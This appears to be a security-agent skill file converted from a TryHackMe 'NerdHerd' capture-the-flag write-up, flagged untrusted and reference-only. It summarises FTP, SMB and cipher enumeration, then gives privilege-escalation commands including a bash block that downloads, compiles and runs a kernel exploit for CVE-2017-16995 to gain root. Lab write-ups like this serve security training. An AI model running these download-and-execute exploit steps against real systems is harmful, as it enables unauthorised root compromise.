---
id: challenge-nerdherd-001a45
name: NerdHerd
description: write-up for room tryhackme room nerdherd. Start with Nmap scan FTP server is running which allow the anonymous users to login. login to FTP and download available files. cannot login to SMB because it require password. When we go though all the file we downloaded, can be notice this detail. we found the owner name, but it little suspicious maybe it can ciphered text, you can check what kind of cipher from here. Cipher Identifier for decipher Vigenere we need key, for now we don't have key so keep enumerate. There is website hosted in port 1337, when we inspect the webpage we there is video li
category: misc
triggers: [nerdherd, general, unknown]
tools: [nmap, wget, file, smbclient]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-d9cf56adb2f9
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# NerdHerd

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-d9cf56adb2f9.json` (`TECH-21FB8D864B96662C`)
**Source validation:** `imported`

## When to use

- NerdHerd
- general
- Unknown

## Steps

### 1. Privilege Escalation

commands to run when login into machine. uname -a sudo -l id find / -user root -perm /4000 2>/dev/null linpeas.sh when we enumerating we find the kernel version is vulnerable. CVE-2017-16995 download to local PC and upload to VM in /tmp folder Finally Root. Happy Hacking!!

```bash
wget http://$IP/45010.c

gcc 45010.c -o exploit

chmod +x exploit

./exploit
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
